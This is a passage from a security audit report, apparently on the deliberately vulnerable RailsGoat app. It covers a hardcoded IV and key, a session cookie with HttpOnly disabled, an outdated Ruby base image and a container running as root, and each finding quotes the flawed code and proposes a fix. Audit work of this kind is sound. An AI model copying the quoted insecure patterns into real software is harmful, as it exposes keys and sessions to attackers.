- **Explanation**: A fixed, hardcoded initialization vector is used for symmetric encryption (the name suggests it accompanies a cipher such as AES/CBC). Reusing the same IV across encryptions with the same key breaks semantic security: identical plaintexts produce identical ciphertexts, and in CBC mode this enables chosen-plaintext and pattern-recovery attacks against encrypted data. Additionally, the hardcoded value exposes the encryption configuration to anyone with repository access. The IV should be randomly generated per encryption operation (e.g., `SecureRandom.random_bytes(16)`) and transmitted alongside the ciphertext, and the key material must never be sourced from constants in code.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded directly in the source and committed to the repository. Anyone with access to the codebase (including former employees, public repository mirrors, or leaked source) knows the key value. Any cryptographic operation that uses this constant (e.g., encryption, token signing, checksums) can be forged or decrypted by an attacker who obtains the source. Additionally, because the key is deterministic and identical across all non-production deployments, ciphertexts and derived values are predictable across environments. The production branch of the conditional leaves `KEY` undefined, which will raise a `NameError` at boot in production rather than falling back to a securely managed secret — a configuration weakness indicating the key-management path is unimplemented (CWE-1188, insecure default initialization). The key should be loaded from environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [HIGH] Session cookie without HttpOnly flag enables theft via XSS
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session store explicitly sets `httponly: false`, which instructs the browser to expose the `_railsgoat_session` cookie to client-side JavaScript via `document.cookie`. This is the Rails session cookie, which contains the session identifier (and, with the default Rails cookie store, the serialized session data itself). Any cross-site scripting (XSS) vulnerability elsewhere in the application allows an attacker to run JavaScript that reads this cookie and exfiltrates it to an attacker-controlled server, enabling full session hijacking and account takeover. Because the application is a Rails app storing sessions in a client-side cookie, the attacker can replay the stolen cookie value directly to impersonate the victim. The secure fix is to omit the `httponly` option (it defaults to `true` in Rails) or explicitly set `httponly: true`.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated, EOL base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: The image pins Ruby 2.6.5, a release that reached end-of-life in March 2022 and is affected by multiple published CVEs in the Ruby interpreter and bundled libraries (e.g., CVE-2021-41817, CVE-2022-28739, CVE-2023-28756 in later 2.6 patches as well). Additionally, `nodejs` is installed from the Debian repository of the old base image, pulling an equally outdated Node.js runtime. An attacker can exploit any of the known, publicly documented memory-corruption or ReDoS vulnerabilities in these runtimes against the deployed container. The image should be rebuilt on a supported, patched base (e.g., `ruby:3.x-slim`) and dependencies kept current.

### [LOW] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:8-10`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
ADD . /myapp
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so the process runs as UID 0 by default. Although the `chgrp 0`/`chmod g+rwX` pattern is intended for OpenShift's arbitrary-UID support, on non-restricted runtimes (plain Docker, Kubernetes without `runAsNonRoot` enforcement) a container escape or application RCE yields root privileges inside the container, increasing impact. Add `USER 1001` (or an equivalent non-root UID) so the container does not rely on the platform to drop privileges.
